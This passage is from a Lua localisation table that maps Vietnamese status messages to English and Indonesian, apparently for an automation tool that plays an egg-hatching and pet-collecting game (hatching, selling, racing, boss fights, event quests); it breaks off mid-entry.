	[" (đã bỏ qua thú được bảo vệ)"] = { " (protected pets excluded)", " (pet dilindungi dikecualikan)" },
	["Không nạp được "] = { "Could not load ", "Tidak dapat memasukkan " },
	["Không ghép được "] = { "Could not fuse ", "Tidak dapat menggabungkan " },
	["Đã ghép 3 "] = { "Fused 3 ", "Menggabungkan 3 " },
	[" (tổng "] = { " (total ", " (total " },
	["không có trứng hợp lệ để đặt"] = {
		"no valid eggs to place",
		"tidak ada telur valid untuk ditempatkan",
	},
	["nhà đầy "] = { "plot full ", "lahan penuh " },
	["chưa có trứng trên nhà"] = { "no eggs on plot yet", "belum ada telur di lahan" },
	["chưa có trứng chín"] = { "no eggs ready to hatch", "belum ada telur siap menetas" },
	["mọi trứng đã có đột biến "] = {
		"all eggs already have mutation ",
		"semua telur sudah memiliki mutasi ",
	},
	["hết thuốc "] = { "out of potion ", "kehabisan ramuan " },
	["Đang cầm trứng"] = { "Carrying an egg", "Sedang membawa telur" },
	[" (thử lại sau "] = { " (retry in ", " (coba lagi dalam " },
	["Đang trong cuộc đua"] = { "Currently racing", "Sedang balapan" },
	["Đang chờ hồi sinh"] = { "Waiting to respawn", "Menunggu respawn" },
	["Không tìm thấy nhà của bạn"] = { "Your plot was not found", "Lahan kamu tidak ditemukan" },
	["Chờ cướp thêm "] = { "Waiting for ", "Menunggu " },
	[" trứng rồi về nhà"] = { " more steals before returning home", " pencurian lagi sebelum pulang" },
	["Chưa nở được "] = { "Could not hatch ", "Belum bisa menetaskan " },
	["Đã nở "] = { "Hatched ", "Menetaskan " },
	["Không đặt được "] = { "Could not place ", "Tidak dapat menempatkan " },
	["Đã đặt "] = { "Placed ", "Menempatkan " },
	["Không tìm được chỗ trống đủ xa trứng khác"] = {
		"No empty space far enough from other eggs",
		"Tidak ada ruang cukup jauh dari telur lain",
	},
	["Nhà đã đầy ("] = { "Plot full (", "Lahan penuh (" },
	[" trứng), nâng nhà để đặt thêm"] = {
		" eggs); upgrade plot for more space",
		" telur); tingkatkan lahan agar lebih luas",
	},
	["Hết chỗ trống cách nhau đủ xa"] = {
		"No suitably spaced empty spots",
		"Tidak ada tempat kosong berjarak cukup",
	},
	["Đột biến thành công "] = { "Mutation succeeded: ", "Mutasi berhasil: " },
	["Đột biến "] = { "Mutation ", "Mutasi " },
	[" chưa ăn: "] = { " not applied: ", " belum diterapkan: " },
	["Chưa rời máy chạy được, thử lại sau"] = {
		"Could not leave treadmill; retrying later",
		"Belum bisa turun treadmill; coba lagi nanti",
	},
	["Về nhà chăm trứng"] = { "Returning home to manage eggs", "Pulang untuk mengurus telur" },
	["Chưa về tới nhà ("] = { "Not home yet (", "Belum sampai rumah (" },
	["Xong chuyến về nhà: "] = { "Home visit complete: ", "Kunjungan rumah selesai: " },
	[" việc"] = { " tasks", " tugas" },
	["Về nhà nhưng chưa làm được việc nào"] = {
		"Reached home but completed no tasks",
		"Sampai rumah tetapi belum menyelesaikan tugas",
	},
	["Không gửi được lệnh bán, thử lại sau"] = {
		"Could not send sell request; retrying later",
		"Tidak dapat mengirim permintaan jual; coba lagi nanti",
	},
	["Game chưa nhận lệnh bán "] = { "Game did not accept selling ", "Game belum menerima penjualan " },
	[" món, thử lại sau 15s"] = { " items; retrying in 15s", " item; coba lagi dalam 15dtk" },
	["Đã bán "] = { "Sold ", "Terjual " },
	[" món (+$"] = { " items (+$", " item (+$" },
	["Không đọc được tự bán của game"] = {
		"Could not read game auto sell",
		"Tidak dapat membaca penjualan otomatis game",
	},
	["Game đang tự bán "] = { "Game is auto selling ", "Game menjual otomatis " },
	[" bậc hiếm"] = { " rarity tiers", " tingkat kelangkaan" },
	["Game tự bán "] = { "Game auto sells ", "Game menjual otomatis " },
	["Đã tắt tự bán của game"] = { "Game auto sell disabled", "Penjualan otomatis game dinonaktifkan" },
	["Game chưa nhận: "] = { "Game has not accepted: ", "Game belum menerima: " },
	["Bấm lần nữa trong 6 giây để xác nhận"] = {
		"Click again within 6 seconds to confirm",
		"Klik lagi dalam 6 detik untuk konfirmasi",
	},
	["Đã gửi lệnh bán mọi thú không được bảo vệ"] = {
		"Requested sale of all unprotected pets",
		"Meminta penjualan semua pet tanpa perlindungan",
	},
	["Túi trứng đầy nhưng mọi trứng đều thuộc diện giữ lại"] = {
		"Egg bag full but all eggs are protected",
		"Tas telur penuh tetapi semua telur dilindungi",
	},
	["Không có gì để bán theo luật hiện tại"] = {
		"Nothing to sell under current rules",
		"Tidak ada yang dijual menurut aturan saat ini",
	},
	["Không có tiền offline"] = { "No offline earnings", "Tidak ada pendapatan offline" },
	["Chưa nhận được tiền offline"] = {
		"Could not claim offline earnings",
		"Belum bisa mengambil pendapatan offline",
	},
	["Đã nhận $"] = { "Claimed $", "Mengambil $" },
	[" tiền offline"] = { " offline earnings", " pendapatan offline" },
	["Nhà đã tối đa (cấp "] = { "Plot already maxed (level ", "Lahan sudah maksimum (level " },
	["Nhà cấp "] = { "Plot level ", "Level lahan " },
	[" cần $"] = { " requires $", " membutuhkan $" },
	[", thiếu $"] = { "; short by $", "; kurang $" },
	["Đang giữ tiền, chưa nâng nhà"] = {
		"Keeping money reserve; plot upgrade paused",
		"Menyimpan cadangan uang; peningkatan lahan ditunda",
	},
	["Chưa nâng được nhà"] = { "Could not upgrade plot", "Belum bisa meningkatkan lahan" },
	["Đã nâng nhà lên cấp "] = { "Upgraded plot to level ", "Lahan ditingkatkan ke level " },
	["Nhà lên cấp "] = { "Plot reached level ", "Lahan mencapai level " },
	["Máy chạy đã đạt cấp "] = { "Treadmill reached level ", "Treadmill mencapai level " },
	["Máy chạy đã tối đa"] = { "Treadmill already maxed", "Treadmill sudah maksimum" },
	["Máy chạy cấp "] = { "Treadmill level ", "Level treadmill " },
	["Đang giữ tiền, chưa nâng máy chạy"] = {
		"Keeping money reserve; treadmill upgrade paused",
		"Menyimpan cadangan uang; peningkatan treadmill ditunda",
	},
	["Chưa nâng được máy chạy: "] = { "Could not upgrade treadmill: ", "Belum bisa meningkatkan treadmill: " },
	["Game chưa nhận nâng máy chạy: "] = {
		"Game has not accepted treadmill upgrade: ",
		"Game belum menerima peningkatan treadmill: ",
	},
	["Đã nâng máy chạy lên cấp "] = { "Upgraded treadmill to level ", "Treadmill ditingkatkan ke level " },
	["Không đọc được danh sách vệt"] = { "Could not read trail list", "Tidak dapat membaca daftar trail" },
	["Đã mua "] = { "Purchased ", "Membeli " },
	["Chưa mua được "] = { "Could not purchase ", "Belum bisa membeli " },
	["Chưa đủ tiền mua vệt"] = { "Not enough money for a trail", "Uang belum cukup untuk trail" },
	["Đang dùng "] = { "Using ", "Menggunakan " },
	["Đã nhận thưởng sổ thú ("] = { "Claimed pet index rewards (", "Mengambil hadiah indeks pet (" },
	[" mục)"] = { " entries)", " entri)" },
	["Sổ thú: "] = { "Pet index: ", "Indeks pet: " },
	["chưa có thưởng"] = { "no rewards yet", "belum ada hadiah" },
	["Đã nhận thưởng "] = { "Claimed reward ", "Mengambil hadiah " },
	["Đã nhận quà nhóm"] = { "Claimed group reward", "Mengambil hadiah grup" },
	["Không tìm thấy nhóm game"] = { "Game group not found", "Grup game tidak ditemukan" },
	["Bạn chưa vào nhóm game"] = { "You have not joined the game group", "Kamu belum bergabung dengan grup game" },
	["Chưa nhận được quà nhóm: "] = { "Could not claim group reward: ", "Belum bisa mengambil hadiah grup: " },
	[", chưa có mốc mới"] = { "; no new milestones", "; belum ada pencapaian baru" },
	["Chưa nhận mốc "] = { "Could not claim milestone ", "Belum bisa mengambil pencapaian " },
	["Đã nhận mốc "] = { "Claimed milestone ", "Mengambil pencapaian " },
	["Tiền $%s · $%s/s · Tốc độ %s\nNhà cấp %s · Máy chạy cấp %s · Vệt %s\nBoss Mastery %s · Token %s · May mắn x%s\nĐặt %d · Nở %d · Bán %d · Ghép %d · Đột biến %d · Nâng %d"] = {
		[[Money $%s · $%s/s · Speed %s
Plot level %s · Treadmill level %s · Trail %s
Boss Mastery %s · Tokens %s · Luck x%s
Placed %d · Hatched %d · Sold %d · Fused %d · Mutated %d · Upgraded %d]],
		[[Uang $%s · $%s/dtk · Kecepatan %s
Level lahan %s · Level treadmill %s · Trail %s
Boss Mastery %s · Token %s · Keberuntungan x%s
Ditempatkan %d · Menetas %d · Terjual %d · Digabung %d · Mutasi %d · Ditingkatkan %d]],
	},
	["Đã đặt %d/%d · Chờ đặt %d · Sẵn nở %d · Túi %d/%d\n%s"] = {
		"Placed %d/%d · Pending %d · Ready to hatch %d · Bag %d/%d\n%s",
		"Ditempatkan %d/%d · Menunggu %d · Siap menetas %d · Tas %d/%d\n%s",
	},
	["\nĐang chờ: "] = { "\nWaiting: ", "\nMenunggu: " },
	[" sẵn nở"] = { " ready to hatch", " siap menetas" },
	["Sẽ bán "] = { "Will sell ", "Akan menjual " },
	[" thú, "] = { " pets, ", " pet, " },
	[" trứng\n"] = { " eggs\n", " telur\n" },
	["Nhà: "] = { "Plot: ", "Lahan: " },
	["Túi trứng đầy, mọi trứng đều được giữ lại"] = {
		"Egg bag full; all eggs protected",
		"Tas telur penuh; semua telur dilindungi",
	},
	[" • %d:%02d"] = { " • %d:%02d", " • %d:%02d" },
	[": lỗi, thử lại sau 3 giây"] = { ": error; retrying in 3 seconds", ": kesalahan; coba lagi dalam 3 detik" },
	[": quá "] = { ": exceeded ", ": melebihi " },
	[" giây, đã dừng"] = { " seconds; stopped", " detik; dihentikan" },
	["Đang mang trứng về khu an toàn"] = { "Bringing egg to safe zone", "Membawa telur ke zona aman" },
	["Mất trứng giữa đường"] = { "Egg lost on the way", "Telur hilang di perjalanan" },
	["Đã tắt, dừng mang trứng"] = { "Disabled; stopping delivery", "Dinonaktifkan; menghentikan pengantaran" },
	["Không về kịp ("] = { "Could not return in time (", "Tidak sempat kembali (" },
	["), thử lại"] = { "); retrying", "); mencoba lagi" },
	["Chưa giao được trứng, thử lại"] = {
		"Could not deliver egg; retrying",
		"Belum bisa mengantar telur; mencoba lagi",
	},
	["Đã giao trứng sự kiện"] = { "Event egg delivered", "Telur event berhasil diantar" },
	["Cần một cây gậy để cướp lại trứng"] = {
		"A bat is required to recover eggs",
		"Butuh pemukul untuk merebut kembali telur",
	},
	["Sự kiện: cần gậy để cướp trứng"] = {
		"Event: bat required to steal eggs",
		"Event: butuh pemukul untuk mencuri telur",
	},
	["Đang đuổi "] = { "Chasing ", "Mengejar " },
	["Đã đánh trúng "] = { "Successfully hit ", "Berhasil memukul " },
	["Race: dùng "] = { "Race: using ", "Balapan: menggunakan " },
	["Chờ xuất phát"] = { "Waiting for start", "Menunggu mulai" },
	["Đang tìm đường đua"] = { "Finding race track", "Mencari lintasan balap" },
	["Đang đua • vòng %s • hạng %s"] = {
		"Racing • lap %s • rank %s",
		"Balapan • putaran %s • peringkat %s",
	},
	["Về đích hạng "] = { "Finished in place ", "Selesai di peringkat " },
	["Đua xe"] = { "Racing", "Balapan" },
	["Chưa thấy cổng đua"] = { "Race gate not found yet", "Gerbang balapan belum ditemukan" },
	["Chưa đủ sức mạnh tốc độ để đua"] = {
		"Not enough speed power to race",
		"Kekuatan kecepatan belum cukup untuk balapan",
	},
	["Đang tới cổng đua"] = { "Heading to race gate", "Menuju gerbang balapan" },
	["Đang vào đường đua"] = { "Entering race track", "Memasuki lintasan balap" },
	["Đã vào đường đua"] = { "Entered race track", "Berhasil masuk lintasan balap" },
	["Không vào được lượt này, chờ lượt sau"] = {
		"Could not join this round; waiting for next",
		"Gagal ikut ronde ini; menunggu berikutnya",
	},
	["Đang vào The Hollow"] = { "Entering The Hollow", "Memasuki The Hollow" },
	["Đã vào The Hollow"] = { "Entered The Hollow", "Berhasil masuk The Hollow" },
	["Đã đăng ký The Hollow, chờ xuất phát"] = {
		"Registered for The Hollow; waiting for start",
		"Terdaftar di The Hollow; menunggu mulai",
	},
	["Không vào được: "] = { "Could not enter: ", "Tidak dapat masuk: " },
	["hết chỗ"] = { "full", "penuh" },
	["Race: nhận mốc "] = { "Race: claimed milestone ", "Balapan: mengambil pencapaian " },
	["Vào đua"] = { "Join race", "Ikut balapan" },
	["Chưa thấy trứng đèn đỏ"] = { "Red light egg not found yet", "Telur lampu merah belum ditemukan" },
	["Đèn đỏ: chưa thấy trứng"] = { "Red light: egg not found yet", "Lampu merah: telur belum ditemukan" },
	["Đang tới trứng đèn đỏ"] = { "Heading to red light egg", "Menuju telur lampu merah" },
	["Đang nhặt trứng"] = { "Picking up egg", "Mengambil telur" },
	["Trứng đèn đỏ"] = { "Red light egg", "Telur lampu merah" },
	["Sao băng đang rơi, chờ chạm đất"] = {
		"Star is falling; waiting for landing",
		"Bintang sedang jatuh; menunggu mendarat",
	},
	["Đang đuổi sao băng"] = { "Chasing shooting star", "Mengejar bintang jatuh" },
	["Đang bắt sao băng"] = { "Catching shooting star", "Menangkap bintang jatuh" },
	["Đã bắt được sao băng"] = { "Caught shooting star", "Berhasil menangkap bintang jatuh" },
	["Né người cầm gậy"] = { "Avoiding bat carriers", "Menghindari pembawa pemukul" },
	["Đang giữ trứng, chạy vòng né người khác"] = {
		"Holding egg; circling to avoid others",
		"Memegang telur; berputar menghindari pemain lain",
	},
	["Chờ trứng sự kiện xuất hiện"] = { "Waiting for event egg to appear", "Menunggu telur event muncul" },
	["Cướp trứng: chờ trứng xuất hiện"] = {
		"Steal eggs: waiting for eggs to appear",
		"Curi telur: menunggu telur muncul",
	},
	["Đang tới nhặt trứng sự kiện"] = { "Heading to event egg", "Menuju telur event" },
	["Đã cầm trứng sự kiện"] = { "Carrying event egg", "Membawa telur event" },
	["%s · còn %d st · làn %d/%d"] = { "%s · %d st left · lane %d/%d", "%s · tersisa %d st · jalur %d/%d" },
	["Chạy trứng T-Rex về"] = { "Bringing T-Rex egg home", "Membawa telur T-Rex pulang" },
	["Chưa thấy trứng T-Rex"] = { "T-Rex egg not found yet", "Telur T-Rex belum ditemukan" },
	["T-Rex: chưa thấy trứng"] = { "T-Rex: egg not found yet", "T-Rex: telur belum ditemukan" },
	["Tới trứng T-Rex"] = { "Heading to T-Rex egg", "Menuju telur T-Rex" },
	["Đang nhặt trứng T-Rex"] = { "Picking up T-Rex egg", "Mengambil telur T-Rex" },
	["T-Rex: bị giẫm lần "] = { "T-Rex: stomp count ", "T-Rex: jumlah terinjak " },
	["Đang vào map sự kiện quái vật"] = { "Entering monster event map", "Memasuki peta event monster" },
	["Đã nhận hết cúp, chờ lượt mới"] = {
		"All trophies claimed; waiting for next round",
		"Semua trofi diambil; menunggu ronde berikutnya",
	},
	["Quái vật: đã nhận hết cúp"] = { "Monsters: all trophies claimed", "Monster: semua trofi diambil" },
	["Đang tới cúp "] = { "Heading to trophy ", "Menuju trofi " },
	["Đã nhận cúp "] = { "Claimed trophy ", "Mengambil trofi " },
	["Chưa nhận được cúp "] = { "Could not claim trophy ", "Belum bisa mengambil trofi " },
	[", thử cái khác"] = { "; trying another", "; mencoba yang lain" },
	["Quái vật: nhận cúp +"] = { "Monsters: trophies +", "Monster: trofi +" },
	["Quái vật"] = { "Monsters", "Monster" },
	["Đang ghi dữ liệu sự kiện "] = { "Recording event data ", "Mencatat data event " },
	["Đã ghi xong dữ liệu sự kiện "] = { "Event data recorded ", "Data event tercatat " },
	["Đang phá lõi "] = { "Destroying core ", "Menghancurkan inti " },
	["Đang dụ quả cầu vào cuộn điện"] = { "Luring orb into coil", "Memancing bola ke kumparan" },
	["Pha quả cầu, chờ nó nhắm vào bạn"] = {
		"Orb phase; waiting for it to target you",
		"Fase bola; menunggu bola menargetkan kamu",
	},
	["Đang đuổi Dr Scramble "] = { "Chasing Dr Scramble ", "Mengejar Dr Scramble " },
	["Bị tóm, đang thoát ra"] = { "Grabbed; escaping", "Tertangkap; melarikan diri" },
	["Chờ boss xuất hiện ("] = { "Waiting for boss (", "Menunggu boss (" },
	["Đánh boss %s • %s / %s"] = { "Fighting boss %s • %s / %s", "Melawan boss %s • %s / %s" },
	["Chưa thấy cổng đấu trường"] = { "Arena gate not found yet", "Gerbang arena belum ditemukan" },
	["Dr Scramble: chưa thấy cổng"] = { "Dr Scramble: gate not found yet", "Dr Scramble: gerbang belum ditemukan" },
	["Đang tới cổng đấu trường"] = { "Heading to arena gate", "Menuju gerbang arena" },
	["Đã vào đấu trường"] = { "Entered arena", "Berhasil masuk arena" },
	["Chưa vào được đấu trường, thử lại sau"] = {
		"Could not enter arena; retrying later",
		"Belum bisa masuk arena; coba lagi nanti",
	},
	["Dr Scramble: chưa vào được đấu trường"] = {
		"Dr Scramble: could not enter arena",
		"Dr Scramble: belum bisa masuk arena",
	},
	["Boss đã gục, rời đấu trường"] = { "Boss defeated; leaving arena", "Boss dikalahkan; keluar arena" },
	["Boss đã bị hạ"] = { "Boss defeated", "Boss dikalahkan" },
	["Phòng lab chưa mở, cần "] = { "Lab locked; requires ", "Lab terkunci; membutuhkan " },
	[" sức mạnh tốc độ"] = { " speed power", " kekuatan kecepatan" },
	["Đã nhận phần thưởng lab"] = { "Claimed lab reward", "Mengambil hadiah lab" },
	["\nBảo hiểm %d/%d • đã đổi %d"] = { "\nPity %d/%d • exchanged %d", "\nJaminan %d/%d • ditukar %d" },
	["\nCòn thiếu: "] = { "\nMissing: ", "\nKurang: " },
	["Trứng công thức không có trên bản đồ, đã đổi công thức miễn phí"] = {
		"Recipe eggs absent from map; used free reroll",
		"Telur resep tidak ada di peta; memakai pergantian gratis",
	},
	[": đủ 3 trứng, bật Tự đổi lab để đổi"] = {
		": 3 eggs ready; enable Auto lab exchange",
		": 3 telur siap; aktifkan Pertukaran lab otomatis",
	},
	["Lab từ chối: "] = { "Lab rejected: ", "Lab menolak: " },
	["Đã đổi "] = { "Exchanged ", "Menukar " },
	[", nhận trứng lab"] = { "; received lab egg", "; menerima telur lab" },
	["Đang lấy vợt bắt bướm"] = { "Getting butterfly net", "Mengambil jaring kupu-kupu" },
	["Đang chế tinh chất bướm"] = { "Crafting butterfly essence", "Membuat esensi kupu-kupu" },
	["Đang nâng cấp bướm "] = { "Upgrading butterflies ", "Meningkatkan kupu-kupu " },
	["Đang vào Cây phép"] = { "Entering Magic Tree", "Memasuki Pohon Ajaib" },
	["Đang ra khỏi Cây phép"] = { "Leaving Magic Tree", "Keluar dari Pohon Ajaib" },
	["Đang lên trạm bướm"] = { "Going up to butterfly station", "Naik ke stasiun kupu-kupu" },
	["Đang quay xuống"] = { "Heading back down", "Kembali turun" },
	["Chờ bướm loại đã chọn xuất hiện"] = {
		"Waiting for selected butterfly types",
		"Menunggu jenis kupu-kupu pilihan",
	},
	["Đang chạy tới vườn bướm"] = { "Heading to butterfly garden", "Menuju taman kupu-kupu" },
	["Đang bắt bướm "] = { "Catching butterfly ", "Menangkap kupu-kupu " },
	[" • đã bắt "] = { " • caught ", " • ditangkap " },
	["Không lấy được vợt, thử lại sau"] = {
		"Could not get net; retrying later",
		"Belum bisa mengambil jaring; coba lagi nanti",
	},
	["Bướm: chờ loại đã chọn"] = {
		"Butterflies: waiting for selected types",
		"Kupu-kupu: menunggu jenis pilihan",
	},
	["Xanh lá %d • Xanh dương %d • Tím %d • Vàng %d • đã bắt %d"] = {
		"Green %d • Blue %d • Purple %d • Gold %d • caught %d",
		"Hijau %d • Biru %d • Ungu %d • Emas %d • ditangkap %d",
	},
	["\nNâng cấp / tinh chất cần mở Cây phép (nhiệm vụ Wisp)"] = {
		"\nUpgrades / essence require Magic Tree (Wisp quests)",
		"\nPeningkatan / esensi membutuhkan Pohon Ajaib (misi Wisp)",
	},
	["\nMáy: "] = { "\nMachine: ", "\nMesin: " },
	["\nBướm đang nở"] = { "\nButterflies emerging", "\nKupu-kupu bermunculan" },
	["\nĐợt bướm tiếp theo sau khoảng %d:%02d"] = {
		"\nNext butterfly wave in about %d:%02d",
		"\nGelombang kupu-kupu berikutnya sekitar %d:%02d",
	},
	["Cần một cây gậy để đánh cây"] = {
		"A bat is required to hit the tree",
		"Butuh pemukul untuk memukul pohon",
	},
	["Great Bloom: cần gậy"] = { "Great Bloom: bat required", "Great Bloom: butuh pemukul" },
	["Đang nhặt pha lê"] = { "Collecting crystals", "Mengambil kristal" },
	["Chờ cây hoa nở"] = { "Waiting for tree to bloom", "Menunggu pohon berbunga" },
	["Great Bloom: chờ cây hoa nở"] = {
		"Great Bloom: waiting for tree to bloom",
		"Great Bloom: menunggu pohon berbunga",
	},
	["Đang đánh cây hoa • pha lê "] = {
		"Hitting blossom tree • crystals ",
		"Memukul pohon sakura • kristal ",
	},
	["Đang tới lò ấp hoa anh đào"] = { "Heading to cherry blossom incubator", "Menuju inkubator sakura" },
	["Không có trứng rảnh để đột biến"] = {
		"No spare eggs to mutate",
		"Tidak ada telur cadangan untuk mutasi",
	},
	["Không nạp được trứng: "] = { "Could not load egg: ", "Tidak dapat memasukkan telur: " },
	["Đang nạp: %d / %d pha lê"] = { "Filling: %d / %d crystals", "Mengisi: %d / %d kristal" },
	["Đã đột biến "] = { "Mutated ", "Memutasikan " },
	[" trứng"] = { " eggs", " telur" },
	["Lò ấp"] = { "Incubator", "Inkubator" },
	["Đã đột biến một trứng"] = { "Mutated one egg", "Berhasil memutasikan satu telur" },
	["Đột biến lỗi: "] = { "Mutation error: ", "Kesalahan mutasi: " },
	["Pha lê "] = { "Crystals ", "Kristal " },
	[" • lò ấp %d / %d"] = { " • incubator %d / %d", " • inkubator %d / %d" },
	["\nGreat Bloom đang bị game tắt"] = {
		"\nGreat Bloom disabled by game",
		"\nGreat Bloom dinonaktifkan oleh game",
	},
	["\nGreat Bloom đang diễn ra"] = { "\nGreat Bloom active", "\nGreat Bloom berlangsung" },
	["\nChưa tới Great Bloom"] = { "\nGreat Bloom not active yet", "\nGreat Bloom belum dimulai" },
	["Chưa đọc được nhiệm vụ Wisp"] = { "Could not read Wisp quest", "Belum bisa membaca misi Wisp" },
	["Cây phép đã mở"] = { "Magic Tree unlocked", "Pohon Ajaib terbuka" },
	["Cần "] = { "Requires ", "Membutuhkan " },
	[" sức mạnh tốc độ, bạn có "] = { " speed power; you have ", " kekuatan kecepatan; kamu memiliki " },
	["Sẵn sàng nhận nhiệm vụ Wisp"] = { "Ready to accept Wisp quest", "Siap menerima misi Wisp" },
	["Xong nhiệm vụ, đưa Wisp về cây"] = {
		"Quest complete; return Wisp to tree",
		"Misi selesai; kembalikan Wisp ke pohon",
	},
	["Đã nhận: "] = { "Accepted: ", "Diterima: " },
	["Bước %s: %s (%d / %s)"] = { "Step %s: %s (%d / %s)", "Tahap %s: %s (%d / %s)" },
	["\nTrộm trứng hợp nhiệm vụ sẽ được tính"] = {
		"\nStealing matching eggs counts toward the quest",
		"\nMencuri telur yang cocok dihitung untuk misi",
	},
	["\nCần ghép một thú Enchanted Forest"] = {
		"\nFuse an Enchanted Forest pet",
		"\nGabungkan pet Enchanted Forest",
	},
	["Đang tới gặp Wisp"] = { "Going to meet Wisp", "Menuju Wisp" },
	["Không tới được chỗ Wisp, thử lại sau"] = {
		"Could not reach Wisp; retrying later",
		"Belum bisa mencapai Wisp; coba lagi nanti",
	},
	["Wisp: không tới được chỗ nhận"] = {
		"Wisp: could not reach quest giver",
		"Wisp: belum bisa mencapai pemberi misi",
	},
	["Đã nhận nhiệm vụ Wisp"] = { "Accepted Wisp quest", "Menerima misi Wisp" },
	["Nhận nhiệm vụ lỗi: "] = { "Quest acceptance failed: ", "Gagal menerima misi: " },
	["Wisp: nhận nhiệm vụ lỗi"] = { "Wisp: quest acceptance failed", "Wisp: gagal menerima misi" },
	["Đang đưa Wisp về cây"] = { "Bringing Wisp back to tree", "Membawa Wisp kembali ke pohon" },
	["Không tới được cây, thử lại sau"] = {
		"Could not reach tree; retrying later",
		"Belum bisa mencapai pohon; coba lagi nanti",
	},
	["Wisp: không tới được cây"] = { "Wisp: could not reach tree", "Wisp: belum bisa mencapai pohon" },
	["Đã phá phong ấn, Cây phép đã mở"] = {
		"Seal broken; Magic Tree unlocked",
		"Segel dihancurkan; Pohon Ajaib terbuka",
	},
	["Trả Wisp lỗi: "] = { "Wisp return failed: ", "Gagal mengembalikan Wisp: " },
	["Wisp: trả Wisp lỗi"] = { "Wisp: return failed", "Wisp: gagal mengembalikan" },
	["Island Wars • %s • máu %s • điểm %s"] = {
		"Island Wars • %s • health %s • score %s",
		"Island Wars • %s • nyawa %s • skor %s",
	},
	["Chờ "] = { "Waiting for ", "Menunggu " },
	[" xuất hiện"] = { " to appear", " muncul" },
	[" • "] = { " • ", " • " },
	["Đang chọn phe"] = { "Choosing a side", "Memilih pihak" },
	["Đang nhặt vật phẩm"] = { "Collecting items", "Mengambil item" },
	["vòng sáng"] = { "light ring", "cincin cahaya" },
	["Ánh sáng vs Bóng tối: chờ vật phẩm"] = {
		"Light vs Darkness: waiting for items",
		"Cahaya vs Kegelapan: menunggu item",
	},
	["Sammy: chờ pin xuất hiện"] = { "Sammy: waiting for batteries", "Sammy: menunggu baterai" },
	["đom đóm"] = { "fireflies", "kunang-kunang" },
	["Cây đậu thần: chờ đom đóm"] = {
		"Beanstalk: waiting for fireflies",
		"Pohon kacang ajaib: menunggu kunang-kunang",
	},
	["Cây đậu thần: chưa thấy chỗ tưới"] = {
		"Beanstalk: watering spot not found",
		"Pohon kacang ajaib: tempat menyiram belum ditemukan",
	},
	["Đang tưới cây đậu"] = { "Watering beanstalk", "Menyiram pohon kacang" },
	["Đang lấy trứng khổng lồ"] = { "Collecting giant egg", "Mengambil telur raksasa" },
	["Đang nhận thưởng cây đậu"] = { "Claiming beanstalk reward", "Mengambil hadiah pohon kacang" },
	["Đã xong lượt này, chờ lượt sau"] = {
		"Round complete; waiting for next",
		"Ronde selesai; menunggu berikutnya",
	},
	["Chờ Race Rally mở cổng"] = { "Waiting for Race Rally gate", "Menunggu gerbang Race Rally" },
	["Race Rally mở cổng"] = { "Race Rally gate open", "Gerbang Race Rally terbuka" },
	["Đua xe admin"] = { "Admin race", "Balapan admin" },
	["The Hollow mở cổng"] = { "The Hollow gate open", "Gerbang The Hollow terbuka" },
	["Bướm nở"] = { "Butterflies emerging", "Kupu-kupu bermunculan" },
	["• "] = { "• ", "• " },
	["• Bạn đang trong cuộc đua"] = { "• You are currently racing", "• Kamu sedang balapan" },
	["Không có sự kiện nào đang diễn ra"] = { "No events currently active", "Tidak ada event aktif saat ini" },
	["Chưa gặp chó"] = { "Dog not found yet", "Anjing belum ditemukan" },
	["Tìm kỷ vật"] = { "Find keepsakes", "Cari kenang-kenangan" },
	["Gặp ngư dân"] = { "Meet fisherman", "Temui nelayan" },
	["Câu chó"] = { "Fish for dog", "Pancing anjing" },
	["Chờ thân ảo để di chuyển"] = { "Waiting for movement readiness", "Menunggu siap bergerak" },
	["Không thấy cổng Halloween"] = { "Halloween portal not found", "Portal Halloween tidak ditemukan" },
	["Đang vào chiều không gian"] = { "Entering dimension", "Memasuki dimensi" },
	["Vào cổng hụt, thử lại sau"] = {
		"Portal entry failed; retrying later",
		"Gagal masuk portal; coba lagi nanti",
	},
	["Không thấy cổng về"] = { "Return portal not found", "Portal pulang tidak ditemukan" },
	["Đang rời chiều không gian"] = { "Leaving dimension", "Keluar dimensi" },
	["Cần có gậy để đánh quái"] = {
		"A bat is required to fight monsters",
		"Butuh pemukul untuk melawan monster",
	},
	["Đang chờ quái"] = { "Waiting for monsters", "Menunggu monster" },
	["Đánh"] = { "Attack", "Serang" },
	["Halloween: trứng thả bị trả về chỗ cũ, chuyển sang hop không thả"] = {
		"Halloween: delivery failed; trying another route",
		"Halloween: pengantaran gagal; mencoba rute lain",
	},
	["Không thấy vùng an toàn"] = { "Safe zone not found", "Zona aman tidak ditemukan" },
	["Đang mang trứng về nhanh"] = { "Delivering egg quickly", "Mengantar telur dengan cepat" },
	["Đang chạy trứng về"] = { "Running egg home", "Membawa telur pulang" },
	["Giao hụt, thử cách khác"] = { "Delivery failed; trying another way", "Gagal mengantar; mencoba cara lain" },
	["Chưa có trứng hợp lọc"] = { "No matching eggs yet", "Belum ada telur cocok" },
	["Đang lấy Royal Mimic"] = { "Collecting Royal Mimic", "Mengambil Royal Mimic" },
	["Đang lấy trứng vùng "] = { "Collecting egg in zone ", "Mengambil telur di zona " },
	["Lấy hụt, đổi trứng khác"] = {
		"Pickup failed; choosing another egg",
		"Gagal mengambil; memilih telur lain",
	},
	["Chờ đợt trứng mới"] = { "Waiting for new egg wave", "Menunggu gelombang telur baru" },
	["Trời tối, trú trong vùng an toàn"] = {
		"Nighttime; sheltering in safe zone",
		"Malam hari; berlindung di zona aman",
	},
	["Không thấy bàn thờ"] = { "Altar not found", "Altar tidak ditemukan" },
	["Chờ bàn thờ mở"] = { "Waiting for altar to open", "Menunggu altar terbuka" },
	["Đang nộp bí ngô"] = { "Submitting pumpkins", "Menyerahkan labu" },
	["Hết bí ngô"] = { "Out of pumpkins", "Labu habis" },
	["Đang bắt bí ngô ("] = { "Catching pumpkins (", "Menangkap labu (" },
	[" đã nộp)"] = { " submitted)", " diserahkan)" },
	["Nhặt kỷ vật "] = { "Collecting keepsake ", "Mengambil kenang-kenangan " },
	["Mang kỷ vật về cho chó"] = { "Returning keepsake to dog", "Mengembalikan kenang-kenangan ke anjing" },
	["Xin cần câu"] = { "Requesting fishing rod", "Meminta joran" },
	["Thả câu tìm chó"] = { "Fishing for dog", "Memancing anjing" },
	["Đuổi theo chó %d/%ds"] = { "Chasing dog %d/%ds", "Mengejar anjing %d/%ddtk" },
	["Nhận thưởng chó ma"] = { "Claiming Ghost Dog reward", "Mengambil hadiah Anjing Hantu" },
	["Gặp chó ma"] = { "Meeting Ghost Dog", "Menemui Anjing Hantu" },
	["Nói chuyện với ngư dân"] = { "Talking to fisherman", "Berbicara dengan nelayan" },
	["Cần cần câu ma (xong nhiệm vụ Chó Ma)"] = {
